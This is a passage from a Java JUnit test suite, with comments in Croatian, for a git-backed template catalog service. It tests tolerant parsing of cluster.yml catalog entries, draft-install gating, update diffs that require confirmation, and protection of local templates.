        assertTrue(failed.await(java.time.Duration.ofSeconds(30)));
        assertEquals("failed", failed.status());
        assertTrue(failed.snapshot().log().contains("v9"), failed.snapshot().log());
    }

    @Test
    void leftoverFetchDirsAreRemovedOnStartup() throws Exception {
        Path catalogs = Files.createDirectories(tmp.resolve("state-left").resolve("catalogs"));
        Path leftover = Files.createDirectories(catalogs.resolve(".fetch-glavni-123").resolve("objects"));
        Files.writeString(leftover.resolve("x"), "x");
        Path kept = Files.createDirectories(catalogs.resolve("glavni"));
        new CatalogService(git, recordingAudit(), jobs, tmp.resolve("state-left"), CatalogService.Limits.DEFAULT,
                true);
        assertFalse(Files.exists(catalogs.resolve(".fetch-glavni-123")));
        assertTrue(Files.exists(kept));
    }

    /** Pokvaren ili dvostruki unos u cluster.yml prikazuje se uz izvor, a klaster se i dalje učitava. */
    @Test
    void catalogEntriesInClusterYmlAreParsedTolerantly() throws Exception {
        git.commit(Map.of("cluster.yml", utf8("name: t\nbaseDomain: example.com\nedgeNode: edge1\ncatalogs:\n"
                + "  - {name: ka, url: 'https://example.com/a.git', ref: v1, skripta: x}\n"
                + "  - {name: kb, url: [nije, tekst], ref: v1}\n"
                + "  - nije-mapa\n"
                + "  - {name: kd, url: 'https://example.com/d.git', ref: v1}\n"
                + "  - {name: kd, url: 'https://example.com/d2.git', ref: v1}\n"
                + "  - {name: ke, url: 'https://example.com/e.git', ref: v1}\n")), Set.of(), "ručno", "test");
        git.push();
        ClusterConfig c = RepoYaml.read(git.read("cluster.yml").orElseThrow(), ClusterConfig.class);
        assertEquals(6, c.catalogs().size());
        List<CatalogService.SourceView> views = service.list();
        assertEquals(6, views.size());
        assertTrue(views.get(0).error().contains("skripta"), views.get(0).error());
        assertTrue(views.get(1).error().contains("url"), views.get(1).error());
        assertNotNull(views.get(2).error());
        assertTrue(views.get(3).error().contains("dvaput"), views.get(3).error());
        assertTrue(views.get(4).error().contains("dvaput"), views.get(4).error());
        assertNull(views.get(5).error());

        // izmjena drugog izvora ne dira pokvarene unose
        service.putSource(new CatalogSource("ke", "https://example.com/e.git", "v2"), "admin");
        String yml = new String(git.read("cluster.yml").orElseThrow(), StandardCharsets.UTF_8);
        assertTrue(yml.contains("skripta") && yml.contains("nije-mapa"), yml);
        assertThrows(ValidationException.class, () -> service.refreshJob("kd", "admin"));
    }

    @Test
    void draftNotInstallableWithoutExplicitFlag() throws Exception {
        catalog.template("nacrt", "0.1.0", "draft", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        service.refresh("glavni", "admin");
        assertEquals("draft", entry("glavni", "nacrt").status());

        String head = git.head();
        ValidationException e = assertThrows(ValidationException.class,
                () -> vendor("nacrt", false, head, "admin"));
        assertEquals("CATALOG_DRAFT", violationCode(e));
        assertEquals(head, git.head());
        assertTrue(git.read("templates/nacrt/template.yml").isEmpty());

        vendor("nacrt", true, head, "admin");
        assertEquals("draft", CatalogIndex.Pin.parse(git.read("templates/nacrt/.source.yml").orElseThrow()).status());
        assertEquals("draft",
                store.list().stream().filter(i -> i.id().equals("nacrt")).findFirst().orElseThrow().status());
    }

    @Test
    void updateShowsDiffAndRequiresConfirm() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        service.refresh("glavni", "admin");
        vendor("demo", false, git.head(), "admin");

        catalog.template("demo", "1.1.0", "stable", DEMO_TPL, demoCompose("1.27.1"), null);
        catalog.writeIndex(1);
        catalog.commit("v2");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v2"), "admin");
        service.refresh("glavni", "admin");

        CatalogService.EntryView e = entry("glavni", "demo");
        assertEquals("1.1.0", e.version());
        assertEquals("1.0.0", e.installedVersion());
        assertTrue(e.updateAvailable());

        CatalogService.Diff d = service.diff("glavni", "demo");
        assertEquals("1.0.0", d.installedVersion());
        assertEquals("1.1.0", d.version());
        assertEquals(git.head(), d.head());
        assertTrue(d.diff().contains("--- a/templates/demo/compose.yml"), d.diff());
        assertTrue(d.diff().contains("+++ b/templates/demo/compose.yml"), d.diff());
        assertTrue(d.diff().contains("-    image: nginx:1.27.0"), d.diff());
        assertTrue(d.diff().contains("+    image: nginx:1.27.1"), d.diff());
        assertFalse(d.diff().contains("template.yml"), "template.yml nije promijenjen: " + d.diff());

        // primjena bez potvrde (ili sa zastarjelim HEAD-om) ne mijenja ništa
        String head = git.head();
        assertThrows(ConflictException.class, () -> vendor("demo", false, null, "admin"));
        assertThrows(ConflictException.class,
                () -> vendor("demo", false, "0".repeat(40), "admin"));
        assertEquals(head, git.head());

        vendor("demo", false, d.head(), "admin");
        assertEquals("katalog glavni@v2: demo 1.1.0", git.log(1, null).getFirst().message());
        assertEquals("1.1.0", CatalogIndex.Pin.parse(git.read("templates/demo/.source.yml").orElseThrow()).version());
        assertFalse(entry("glavni", "demo").updateAvailable());
    }

    @Test
    void localTemplateIsNotOverwrittenAndLocalEditsAreShown() throws Exception {
        catalog.template("demo", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.template("vlastiti", "1.0.0", "stable", DEMO_TPL, demoCompose("1.27.0"), null);
        catalog.commit("v1");
        service.putSource(new CatalogSource("glavni", catalog.url(), "v1"), "admin");
        service.refresh("glavni", "admin");
        git.commit(Map.of("templates/vlastiti/template.yml", utf8(DEMO_TPL), "templates/vlastiti/compose.yml",
                utf8(demoCompose("1.25.0"))), Set.of(), "vlastiti predložak", "test");
        git.push();

        assertTrue(entry("glavni", "vlastiti").localTemplate());
        ValidationException e = assertThrows(ValidationException.class,
                () -> vendor("vlastiti", false, git.head(), "admin"));
        assertEquals("CATALOG_LOCAL_TEMPLATE", violationCode(e));

        vendor("demo", false, git.head(), "admin");
        git.commit(Map.of("templates/demo/compose.yml", utf8(demoCompose("1.27.9"))), Set.of(), "ručno", "test");
        git.push();
        CatalogService.EntryView demo = entry("glavni", "demo");
        assertTrue(demo.modified());
        assertFalse(demo.updateAvailable(), "ista verzija u katalogu: lokalna izmjena nije nova verzija");
        assertTrue(service.diff("glavni", "demo").diff().contains("-    image: nginx:1.27.9"));
    }
}
